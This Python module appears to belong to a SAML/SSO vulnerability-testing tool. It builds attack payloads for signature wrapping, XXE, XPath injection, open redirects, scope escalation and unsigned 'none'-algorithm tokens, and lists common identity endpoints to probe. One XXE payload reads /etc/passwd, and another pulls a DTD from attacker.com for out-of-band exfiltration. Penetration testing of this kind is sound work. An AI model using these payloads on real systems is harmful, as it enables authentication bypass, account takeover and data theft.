"""SAML/SSO Vulnerability Testing module."""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any
from enum import Enum
import base64
import xml.etree.ElementTree as ET
import re
import zlib
import urllib.parse
import json


class SAMLVector(str, Enum):
    """Types of SAML attack vectors."""
    SIGNATURE_WRAPPING = "signature_wrapping"
    ASSERTION_REPLAY = "assertion_replay"
    XML_EXTERNAL_ENTITY = "xml_external_entity"
    XPATH_INJECTION = "xpath_injection"
    SIGNATURE_EXCLUSION = "signature_exclusion"
    COMMENT_INJECTION = "comment_injection"
    NAMEID_FORMAT_CONFUSION = "nameid_format_confusion"
    AUDIENCE_RESTRICTION_BYPASS = "audience_restriction_bypass"
    RECIPIENT_VALIDATION_BYPASS = "recipient_validation_bypass"
    TIME_VALIDITY_MANIPULATION = "time_validity_manipulation"
    CERTIFICATE_ROLL_OVER = "certificate_roll_over"
    ENCRYPTION_ORACLE = "encryption_oracle"


class SSOVector(str, Enum):
    """Types of SSO attack vectors."""
    OPEN_REDIRECT = "open_redirect"
    STATE_PARAMETER = "state_parameter"
    PKCE_BYPASS = "pkce_bypass"
    TOKEN_REPLAY = "token_replay"
    SCOPE_ESCALATION = "scope_escalation"
    CLIENT_CREDENTIALS = "client_credentials"
    IMPLICIT_FLOW = "implicit_flow"
    DEVICE_CODE = "device_code"
    REFRESH_TOKEN = "refresh_token"
    ID_TOKEN_VALIDATION = "id_token_validation"


@dataclass
class SAMLPayload:
    """A SAML test payload."""
    name: str
    vector: SAMLVector
    payload: str
    description: str
    requires_signing: bool = False


@dataclass
class SSOPayload:
    """An SSO test payload."""
    name: str
    vector: SSOVector
    params: dict[str, str]
    description: str


def generate_saml_payloads() -> list[SAMLPayload]:
    """Generate SAML test payloads for various attack vectors."""
    payloads = []

    # Signature Wrapping - classic SAML attack
    payloads.append(SAMLPayload(
        name="signature_wrapping_basic",
        vector=SAMLVector.SIGNATURE_WRAPPING,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_attacker" Version="2.0" IssueInstant="2024-01-01T00:00:00Z"
    Destination="https://sp.example.com/acs">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
    <ds:SignedInfo>
      <ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>
      <ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>
      <ds:Reference URI="#_legit">
        <ds:Transforms>
          <ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/>
          <ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>
        </ds:Transforms>
        <ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>
        <ds:DigestValue>...</ds:DigestValue>
      </ds:Reference>
    </ds:SignedInfo>
    <ds:SignatureValue>...</ds:SignatureValue>
    <ds:KeyInfo>
      <ds:X509Data><ds:X509Certificate>...</ds:X509Certificate></ds:X509Data>
    </ds:KeyInfo>
  </ds:Signature>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_legit" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Issuer>https://idp.example.com</saml:Issuer>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">victim@company.com</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData Recipient="https://sp.example.com/acs" NotOnOrAfter="2025-01-01T00:00:00Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore="2024-01-01T00:00:00Z" NotOnOrAfter="2025-01-01T00:00:00Z">
      <saml:AudienceRestriction><saml:Audience>https://sp.example.com</saml:Audience></saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AuthnStatement AuthnInstant="2024-01-01T00:00:00Z" SessionIndex="_session">
      <saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef></saml:AuthnContext>
    </saml:AuthnStatement>
  </saml:Assertion>
</samlp:Response>""",
        description="Signature wrapping attack - wraps legitimate assertion in malicious response",
        requires_signing=True,
    ))

    # XML External Entity (XXE)
    payloads.append(SAMLPayload(
        name="xxe_basic",
        vector=SAMLVector.XML_EXTERNAL_ENTITY,
        payload='''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE samlp:Response [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_xxe" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&xxe;</saml:Issuer>
</samlp:Response>''',
        description="XXE attack via external entity in SAML response",
    ))

    # XXE with parameter entities (bypass some filters)
    payloads.append(SAMLPayload(
        name="xxe_parameter_entity",
        vector=SAMLVector.XML_EXTERNAL_ENTITY,
        payload='''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE samlp:Response [
  <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
  %remote;
  %int;
  %send;
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_xxe2" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&exfil;</saml:Issuer>
</samlp:Response>''',
        description="XXE with parameter entities for out-of-band exfiltration",
    ))

    # XPath Injection in SAML
    payloads.append(SAMLPayload(
        name="xpath_injection_nameid",
        vector=SAMLVector.XPATH_INJECTION,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_xpath" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_xpath_assert" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin' or '1'='1</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>""",
        description="XPath injection in NameID to bypass authentication",
    ))

    # Signature Exclusion - remove signature
    payloads.append(SAMLPayload(
        name="signature_exclusion",
        vector=SAMLVector.SIGNATURE_EXCLUSION,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_nosig" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_nosig_assert" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Issuer>https://idp.example.com</saml:Issuer>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">victim@company.com</saml:NameID>
    </saml:Subject>
    <saml:Conditions NotBefore="2024-01-01T00:00:00Z" NotOnOrAfter="2025-01-01T00:00:00Z">
      <saml:AudienceRestriction><saml:Audience>https://sp.example.com</saml:Audience></saml:AudienceRestriction>
    </saml:Conditions>
  </saml:Assertion>
</samlp:Response>""",
        description="SAML response without signature - tests if SP validates signatures",
    ))

    # Comment Injection - inject comments to bypass signature validation
    payloads.append(SAMLPayload(
        name="comment_injection",
        vector=SAMLVector.COMMENT_INJECTION,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_comment" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#"><!-- Injected comment --></ds:Signature>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_comment_assert" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress"><!--comment-->victim@company.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>""",
        description="Comment injection to manipulate canonicalization",
    ))

    # NameID Format Confusion
    payloads.append(SAMLPayload(
        name="nameid_format_confusion",
        vector=SAMLVector.NAMEID_FORMAT_CONFUSION,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_nameid" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_nameid_assert" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">admin@company.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>""",
        description="NameID format confusion - using unspecified format to bypass validation",
    ))

    # Audience Restriction Bypass
    payloads.append(SAMLPayload(
        name="audience_bypass",
        vector=SAMLVector.AUDIENCE_RESTRICTION_BYPASS,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_aud" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_aud_assert" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Conditions NotBefore="2024-01-01T00:00:00Z" NotOnOrAfter="2025-01-01T00:00:00Z">
      <saml:AudienceRestriction><saml:Audience>https://attacker.com</saml:Audience></saml:AudienceRestriction>
    </saml:Conditions>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">victim@company.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>""",
        description="Audience restriction bypass - wrong audience in assertion",
    ))

    # Recipient Validation Bypass
    payloads.append(SAMLPayload(
        name="recipient_bypass",
        vector=SAMLVector.RECIPIENT_VALIDATION_BYPASS,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_recip" Version="2.0" IssueInstant="2024-01-01T00:00:00Z"
    Destination="https://attacker.com/acs">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_recip_assert" Version="2.0"
    IssueInstant="2024-01-01T00:00:00Z">
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">victim@company.com</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData Recipient="https://attacker.com/acs" NotOnOrAfter="2025-01-01T00:00:00Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>""",
        description="Recipient validation bypass - wrong recipient in SubjectConfirmationData",
    ))

    # Time Validity Manipulation
    payloads.append(SAMLPayload(
        name="time_manipulation_future",
        vector=SAMLVector.TIME_VALIDITY_MANIPULATION,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_time" Version="2.0" IssueInstant="2030-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_time_assert" Version="2.0"
    IssueInstant="2030-01-01T00:00:00Z">
    <saml:Conditions NotBefore="2030-01-01T00:00:00Z" NotOnOrAfter="2040-01-01T00:00:00Z">
      <saml:AudienceRestriction><saml:Audience>https://sp.example.com</saml:Audience></saml:AudienceRestriction>
    </saml:Conditions>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">victim@company.com</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData Recipient="https://sp.example.com/acs" NotOnOrAfter="2040-01-01T00:00:00Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>""",
        description="Time validity manipulation - future timestamps",
    ))

    # Encrypted Assertion (tests decryption oracle)
    payloads.append(SAMLPayload(
        name="encrypted_assertion",
        vector=SAMLVector.ENCRYPTION_ORACLE,
        payload="""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_enc" Version="2.0" IssueInstant="2024-01-01T00:00:00Z">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example.com</saml:Issuer>
  <saml:EncryptedAssertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
    <xenc:EncryptedData xmlns:xenc="http://www.w3.org/2001/04/xmlenc#" Type="http://www.w3.org/2001/04/xmlenc#Element">
      <xenc:EncryptionMethod Algorithm="http://www.w3.org/2001/04/xmlenc#aes256-cbc"/>
      <ds:KeyInfo xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
        <xenc:EncryptedKey>
          <xenc:EncryptionMethod Algorithm="http://www.w3.org/2001/04/xmlenc#rsa-oaep-mgf1p"/>
          <xenc:CipherData><xenc:CipherValue>...</xenc:CipherValue></xenc:CipherData>
        </xenc:EncryptedKey>
      </ds:KeyInfo>
      <xenc:CipherData><xenc:CipherValue>...</xenc:CipherValue></xenc:CipherData>
    </xenc:EncryptedData>
  </saml:EncryptedAssertion>
</samlp:Response>""",
        description="Encrypted assertion - tests for padding oracle attacks",
    ))

    return payloads


def generate_sso_payloads() -> list[SSOPayload]:
    """Generate SSO/OIDC test payloads."""
    payloads = []

    # Open redirect in redirect_uri
    redirect_payloads = [
        "https://attacker.com",
        "https://sp.example.com.attacker.com",
        "https://sp.example.com@attacker.com",
        "https://attacker.com/?redirect=https://sp.example.com",
        "/attacker.com",
        "//attacker.com",
        "https://sp.example.com%2F..%2Fattacker.com",
        "https://sp.example.com.attacker.com%23",
        "https://sp.example.com\\attacker.com",
        "https://sp.example.com/../attacker.com",
    ]
    for rp in redirect_payloads:
        payloads.append(SSOPayload(
            name=f"open_redirect_{rp[:20].replace('/', '_').replace(':', '_').replace('.', '_')}",
            vector=SSOVector.OPEN_REDIRECT,
            params={"redirect_uri": rp, "response_type": "code", "client_id": "test", "scope": "openid"},
            description=f"Open redirect test: {rp}",
        ))

    # State parameter tests
    state_tests = [
        "",  # Missing state
        "static",  # Static state
        "123456",  # Weak state
        "test",  # Predictable state
        "csrf_token",  # Common name
    ]
    for st in state_tests:
        payloads.append(SSOPayload(
            name=f"state_{st or 'missing'}",
            vector=SSOVector.STATE_PARAMETER,
            params={"redirect_uri": "https://sp.example.com/callback", "response_type": "code",
                   "client_id": "test", "scope": "openid", "state": st} if st else
                   {"redirect_uri": "https://sp.example.com/callback", "response_type": "code",
                    "client_id": "test", "scope": "openid"},
            description=f"State parameter test: {st or 'missing'}",
        ))

    # PKCE bypass tests
    pkce_tests = [
        {"code_challenge": "weak", "code_challenge_method": "plain"},
        {"code_challenge": "plain_text_challenge", "code_challenge_method": "plain"},
        {"code_challenge": "", "code_challenge_method": "S256"},
        {"code_challenge_method": "S256"},  # Missing challenge
        {"code_challenge": "a" * 100, "code_challenge_method": "S256"},  # Long challenge
    ]
    for i, pt in enumerate(pkce_tests):
        payloads.append(SSOPayload(
            name=f"pkce_bypass_{i}",
            vector=SSOVector.PKCE_BYPASS,
            params={"redirect_uri": "https://sp.example.com/callback", "response_type": "code",
                   "client_id": "test", "scope": "openid", **pt},
            description=f"PKCE bypass test: {pt}",
        ))

    # Scope escalation
    scope_tests = [
        "openid profile email admin",
        "openid profile email *",
        "openid profile email offline_access admin",
        "openid profile email https://api.example.com/admin",
        "openid profile email roles.all",
    ]
    for st in scope_tests:
        payloads.append(SSOPayload(
            name=f"scope_escalation_{st[:20].replace(' ', '_').replace('/', '_')}",
            vector=SSOVector.SCOPE_ESCALATION,
            params={"redirect_uri": "https://sp.example.com/callback", "response_type": "code",
                   "client_id": "test", "scope": st},
            description=f"Scope escalation: {st}",
        ))

    # Client credentials flow tests
    payloads.append(SSOPayload(
        name="client_credentials_public",
        vector=SSOVector.CLIENT_CREDENTIALS,
        params={"grant_type": "client_credentials", "client_id": "public_client", "scope": "admin"},
        description="Client credentials with public client",
    ))

    # Implicit flow tests
    payloads.append(SSOPayload(
        name="implicit_flow_token_in_fragment",
        vector=SSOVector.IMPLICIT_FLOW,
        params={"redirect_uri": "https://sp.example.com/callback#access_token=test&token_type=bearer",
               "response_type": "token", "client_id": "test", "scope": "openid"},
        description="Implicit flow with token in fragment",
    ))

    # Device code flow
    payloads.append(SSOPayload(
        name="device_code_polling",
        vector=SSOVector.DEVICE_CODE,
        params={"grant_type": "urn:ietf:params:oauth:grant-type:device_code",
               "device_code": "test_device_code", "client_id": "test"},
        description="Device code flow token polling",
    ))

    # Refresh token tests
    payloads.append(SSOPayload(
        name="refresh_token_replay",
        vector=SSOVector.REFRESH_TOKEN,
        params={"grant_type": "refresh_token", "refresh_token": "old_refresh_token",
               "client_id": "test", "scope": "openid admin"},
        description="Refresh token replay with escalated scope",
    ))

    # ID Token validation bypass
    payloads.append(SSOPayload(
        name="id_token_none_alg",
        vector=SSOVector.ID_TOKEN_VALIDATION,
        params={"id_token": "eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.",
               "client_id": "test"},
        description="ID Token with none algorithm",
    ))

    return payloads


def decode_saml_response(encoded: str) -> str | None:
    """Decode a base64/DEFLATE encoded SAML response."""
    try:
        # Try base64 decode
        decoded = base64.b64decode(encoded)
        # Try DEFLATE decompress
        try:
            return zlib.decompress(decoded, -zlib.MAX_WBITS).decode('utf-8')
        except zlib.error:
            return decoded.decode('utf-8')
    except Exception:
        return None


def parse_saml_assertion(xml_str: str) -> dict[str, Any] | None:
    """Parse SAML assertion and extract key fields."""
    try:
        root = ET.fromstring(xml_str)
        ns = {
            'samlp': 'urn:oasis:names:tc:SAML:2.0:protocol',
            'saml': 'urn:oasis:names:tc:SAML:2.0:assertion',
            'ds': 'http://www.w3.org/2000/09/xmldsig#',
            'xenc': 'http://www.w3.org/2001/04/xmlenc#'
        }

        result = {}

        # Find assertion
        assertion = root.find('.//saml:Assertion', ns)
        if assertion is None:
            return None

        result['assertion_id'] = assertion.get('ID')
        result['issue_instant'] = assertion.get('IssueInstant')
        result['version'] = assertion.get('Version')

        # Issuer
        issuer = assertion.find('saml:Issuer', ns)
        if issuer is not None:
            result['issuer'] = issuer.text

        # Subject/NameID
        subject = assertion.find('saml:Subject', ns)
        if subject is not None:
            nameid = subject.find('saml:NameID', ns)
            if nameid is not None:
                result['nameid'] = nameid.text
                result['nameid_format'] = nameid.get('Format')

            # SubjectConfirmation
            sc = subject.find('saml:SubjectConfirmation', ns)
            if sc is not None:
                result['subject_confirmation_method'] = sc.get('Method')
                scd = sc.find('saml:SubjectConfirmationData', ns)
                if scd is not None:
                    result['recipient'] = scd.get('Recipient')
                    result['not_on_or_after'] = scd.get('NotOnOrAfter')

        # Conditions
        conditions = assertion.find('saml:Conditions', ns)
        if conditions is not None:
            result['not_before'] = conditions.get('NotBefore')
            result['not_on_or_after'] = conditions.get('NotOnOrAfter')
            audiences = conditions.findall('saml:AudienceRestriction/saml:Audience', ns)
            result['audiences'] = [a.text for a in audiences]

        # Signature
        signature = assertion.find('ds:Signature', ns)
        result['has_signature'] = signature is not None

        # AuthnStatement
        authn = assertion.find('saml:AuthnStatement', ns)
        if authn is not None:
            result['authn_instant'] = authn.get('AuthnInstant')
            authn_ctx = authn.find('saml:AuthnContext/saml:AuthnContextClassRef', ns)
            if authn_ctx is not None:
                result['authn_context_class'] = authn_ctx.text

        return result
    except ET.ParseError:
        return None
    except Exception:
        return None


def detect_saml_vulnerabilities(parsed: dict[str, Any]) -> list[dict[str, Any]]:
    """Detect vulnerabilities in parsed SAML assertion."""
    vulns = []

    # Check for missing signature
    if not parsed.get('has_signature'):
        vulns.append({
            'type': 'missing_signature',
            'severity': 'critical',
            'description': 'SAML assertion is not signed',
            'cwe': '347',
        })

    # Check NameID format
    nameid_format = parsed.get('nameid_format', '')
    if 'unspecified' in nameid_format:
        vulns.append({
            'type': 'weak_nameid_format',
            'severity': 'medium',
            'description': 'NameID uses unspecified format',
            'cwe': '287',
        })

    # Check audience restriction
    audiences = parsed.get('audiences', [])
    if not audiences:
        vulns.append({
            'type': 'missing_audience_restriction',
            'severity': 'high',
            'description': 'No AudienceRestriction in conditions',
            'cwe': '287',
        })

    # Check recipient validation
    recipient = parsed.get('recipient')
    if not recipient:
        vulns.append({
            'type': 'missing_recipient',
            'severity': 'high',
            'description': 'No Recipient in SubjectConfirmationData',
            'cwe': '287',
        })

    # Check time validity
    not_on_or_after = parsed.get('not_on_or_after')
    if not_on_or_after:
        # Could check if too far in future
        pass

    # Check for encryption without signature
    # Would need to check for EncryptedAssertion

    return vulns


def test_sso_endpoint(client, url: str, payload: SSOPayload) -> dict[str, Any]:
    """Test an SSO endpoint with a payload."""
    try:
        r = client.get(url, params=payload.params, allow_redirects=False)
        return {
            'status_code': r.status_code,
            'location': r.headers.get('Location'),
            'set_cookie': r.headers.get('Set-Cookie'),
            'body': r.text[:1000],
            'headers': dict(r.headers),
        }
    except Exception as e:
        return {'error': str(e)}


# Known SAML/SSO endpoints to test
SAML_ENDPOINTS = [
    "/saml/acs",
    "/saml/sso",
    "/saml/login",
    "/saml/SSO",
    "/SAML/ACS",
    "/SSO",
    "/sso/saml",
    "/auth/saml",
    "/login/saml",
]

OIDC_ENDPOINTS = [
    "/.well-known/openid-configuration",
    "/oauth/authorize",
    "/oauth/token",
    "/oauth/userinfo",
    "/oauth/introspect",
    "/oauth/revoke",
    "/oidc/authorize",
    "/oidc/token",
    "/oidc/userinfo",
    "/auth/realms/master/protocol/openid-connect/auth",
    "/auth/realms/master/protocol/openid-connect/token",
    "/connect/authorize",
    "/connect/token",
    "/connect/userinfo",
]